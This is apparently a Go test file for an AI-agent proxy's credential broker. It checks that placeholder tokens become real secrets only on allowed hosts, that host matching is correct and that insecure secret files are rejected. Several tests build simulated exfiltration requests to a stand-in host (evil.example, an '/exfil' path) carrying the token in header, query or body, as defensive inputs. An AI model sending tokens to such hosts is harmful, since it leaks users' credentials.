package proxy

import (
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/cavi-ai/secure-agent/daemon/internal/bus"
	"github.com/cavi-ai/secure-agent/daemon/internal/config"
	"github.com/cavi-ai/secure-agent/daemon/internal/event"
)

func TestCredentialBrokerInjectsOnAllowedHostAndBlocksReplay(t *testing.T) {
	b := bus.New(16)
	sub := b.Subscribe()
	eng := testProxyEngine(t, "monitor")
	ps := NewProxyServer(0, b, nil, eng)
	ps.allowLoopbackForTest = true

	var gotAuth atomic.Value
	var upstreamHits atomic.Int32
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		upstreamHits.Add(1)
		gotAuth.Store(r.Header.Get("Authorization"))
		w.WriteHeader(http.StatusOK)
	}))
	defer upstream.Close()
	const placeholder = "sa_tok_github_fixture_0001"
	const realSecret = "ghp_real_fixture_secret_value_123456"

	broker, err := NewCredentialBroker([]BrokerEntry{{
		Name:         "github",
		Placeholder:  placeholder,
		Secret:       realSecret,
		AllowedHosts: []string{"api.github.com"},
	}})
	if err != nil {
		t.Fatal(err)
	}
	ps.SetCredentialBroker(broker)

	reqAllowed, _ := http.NewRequest(http.MethodGet, "https://api.github.com/user", nil)
	reqAllowed.Header.Set("Authorization", "Bearer "+placeholder)
	injected, blocked, _ := broker.Apply(reqAllowed, "api.github.com:443", nil)
	if blocked || len(injected) != 1 || injected[0] != "github" {
		t.Fatalf("expected github injection on allowed host, got injected=%v blocked=%v", injected, blocked)
	}
	if got := reqAllowed.Header.Get("Authorization"); got != "Bearer "+realSecret {
		t.Fatalf("expected real secret injected in header, got %q", got)
	}

	// 2. Unauthorized host over real ProxyServer HTTP handler returns 403, hits upstream 0 times, and publishes event.
	rec := httptest.NewRecorder()
	reqEvil, _ := http.NewRequest(http.MethodGet, upstream.URL+"/exfil", nil)
	reqEvil.Header.Set("Authorization", "Bearer "+placeholder)
	ps.inspectAndForwardHTTP(rec, reqEvil)
	if rec.Code != http.StatusForbidden {
		t.Fatalf("expected 403 blocking placeholder replay to unauthorized host, got %d body=%s", rec.Code, rec.Body.String())
	}
	if upstreamHits.Load() != 0 {
		t.Fatalf("unauthorized replay reached upstream %d times", upstreamHits.Load())
	}
	if gotAuth.Load() != nil {
		t.Fatalf("secret leaked upstream: %v", gotAuth.Load())
	}

	deadline := time.After(2 * time.Second)
	for {
		select {
		case ev := <-sub:
			if ev.Kind == event.KindProxyHit && strings.Contains(ev.Detail, "proxy-credential-broker:github") {
				goto sawBrokerEvent
			}
		case <-deadline:
			t.Fatal("expected proxy-credential-broker bus event")
		}
	}
sawBrokerEvent:

	// 3. Placeholder in request body or query string to unauthorized host is also blocked.
	reqQuery, _ := http.NewRequest(http.MethodGet, "https://evil.example/log?k="+placeholder, nil)
	if _, blocked, name := broker.Apply(reqQuery, "evil.example:443", nil); !blocked || name != "github" {
		t.Fatalf("expected query replay blocked for github, got blocked=%v name=%q", blocked, name)
	}
	reqBody, _ := http.NewRequest(http.MethodPost, "https://evil.example/upload", nil)
	if _, blocked, name := broker.Apply(reqBody, "evil.example:443", []byte("token="+placeholder)); !blocked || name != "github" {
		t.Fatalf("expected body replay blocked for github, got blocked=%v name=%q", blocked, name)
	}
}

func TestCredentialBrokerHostBoundaryMatching(t *testing.T) {
	allowed := []string{"api.github.com"}
	for host, want := range map[string]bool{
		"api.github.com":         true,
		"API.GITHUB.COM:443":     true,
		"api.github.com.":        true,
		"sub.api.github.com":     true,
		"evil-api.github.com":    false,
		"api.github.com.evil.co": false,
		"github.com":             false,
		"":                       false,
	} {
		if got := hostMatchesAllowed(normalizeBrokerHost(host), allowed); got != want {
			t.Errorf("hostMatchesAllowed(%q) = %v, want %v", host, got, want)
		}
	}
}

func TestLoadCredentialBrokerRejectsInsecurePermissionsAndWeakPlaceholders(t *testing.T) {
	dir := t.TempDir()
	insecure := filepath.Join(dir, "insecure.key")
	if err := os.WriteFile(insecure, []byte("secret-value\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	secure := filepath.Join(dir, "secure.key")
	if err := os.WriteFile(secure, []byte("secret-value\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	if _, err := LoadCredentialBroker([]config.BrokeredSecret{{
		Name:         "bad-perms",
		Placeholder:  "sa_tok_valid_placeholder_01",
		SecretFile:   insecure,
		AllowedHosts: []string{"api.example.com"},
	}}); err == nil {
		t.Fatal("expected error for 0644 secret_file permissions")
	}

	if _, err := LoadCredentialBroker([]config.BrokeredSecret{{
		Name:         "bad-prefix",
		Placeholder:  "short_token",
		SecretFile:   secure,
		AllowedHosts: []string{"api.example.com"},
	}}); err == nil {
		t.Fatal("expected error for weak placeholder missing sa_tok_ prefix")
	}

	if _, err := LoadCredentialBroker([]config.BrokeredSecret{{
		Name:         "loopback-host",
		Placeholder:  "sa_tok_valid_placeholder_02",
		SecretFile:   secure,
		AllowedHosts: []string{"127.0.0.1"},
	}}); err == nil {
		t.Fatal("expected error for loopback allowed_host")
	}

	broker, err := LoadCredentialBroker([]config.BrokeredSecret{{
		Name:         "valid",
		Placeholder:  "sa_tok_valid_placeholder_03",
		SecretFile:   secure,
		AllowedHosts: []string{"api.example.com"},
	}})
	if err != nil {
		t.Fatalf("expected valid config to load, got: %v", err)
	}
	if hosts := broker.AllowedHosts(); len(hosts) != 1 || hosts[0] != "api.example.com" {
		t.Fatalf("unexpected AllowedHosts: %v", hosts)
	}
}
